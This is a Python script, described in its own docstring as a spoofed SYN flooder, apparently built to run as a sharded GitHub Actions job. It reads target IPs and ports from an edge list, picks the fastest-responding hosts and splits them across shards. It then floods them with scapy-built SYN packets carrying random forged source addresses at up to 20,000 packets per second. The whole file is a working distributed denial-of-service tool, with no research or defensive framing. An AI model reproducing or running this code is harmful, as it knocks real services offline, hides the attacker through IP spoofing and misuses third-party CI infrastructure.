"""Spoofed SYN flooder for a shard of the edge list. GHA-job friendly, no fork."""
import os, random, socket, sys, time

SHARD = int(os.environ.get("SHARD", "0"))
SHARDS = int(os.environ.get("SHARDS", "20"))
DURATION = int(os.environ.get("DURATION", "900"))
RATE = int(os.environ.get("RATE", "20000"))
EDGES = os.environ.get("EDGES", "edges.txt")
BATCH = 250

def log(*a): print(*a, flush=True)

def rtt(ip, port):
    t = time.time()
    try:
        s = socket.create_connection((ip, port), timeout=3); s.close()
        return (time.time() - t) * 1000
    except Exception:
        return 9999

rows = []
for line in open(EDGES):
    line = line.strip()
    if line:
        ep = line.split("\t")[0]
        ip, _, port = ep.partition(":")
        try:
            rows.append((ip, int(port)))
        except ValueError:
            pass

ranked = sorted(((rtt(ip, p), ip, p) for ip, p in rows), key=lambda x: x[0])[:24]
mine = [(r[1], r[2], r[0]) for i, r in enumerate(ranked) if i % SHARDS == (SHARD % SHARDS)]
if not mine:
    log(f"shard {SHARD} empty"); sys.exit(0)
log("shard %d: %s" % (SHARD, [(r[0], r[1], round(r[2])) for r in mine]))

from scapy.all import IP, TCP, send, conf
try:
    conf.iface = conf.route.route("0.0.0.0")[0]
    log("iface=%s" % conf.iface)
except Exception as e:
    log("iface auto failed: %r" % e)

per_tgt = max(RATE // max(len(mine), 1), 300)

def rnd_ip():
    return "%d.%d.%d.%d" % (random.randint(1, 223), random.randint(0, 255),
                            random.randint(0, 255), random.randint(1, 254))

end = time.time() + DURATION
sent = 0
t0 = time.time()
last = 0.0
idx = 0
while time.time() < end:
    tgt = mine[idx % len(mine)]; idx += 1
    pkts = [IP(src=rnd_ip(), dst=tgt[0]) /
            TCP(sport=random.randint(1024, 65535), dport=tgt[1], flags="S",
                seq=random.randint(0, 2 ** 32 - 1)) for _ in range(BATCH)]
    s0 = time.time()
    try:
        send(pkts, verbose=0, iface=conf.iface)
        sent += len(pkts)
    except Exception:
        pass
    now = time.time()
    if now - last > 15:
        last = now
        log("t+%ds sent=%d rate=%.0f pps" % (now - t0, sent, sent / max(now - t0, 1)))
    slack = (len(mine) / float(per_tgt)) * BATCH - (now - s0)
    time.sleep(max(slack, 0.002))

log("done sent=%d avg=%.0f pps" % (sent, sent / max(time.time() - t0, 1)))
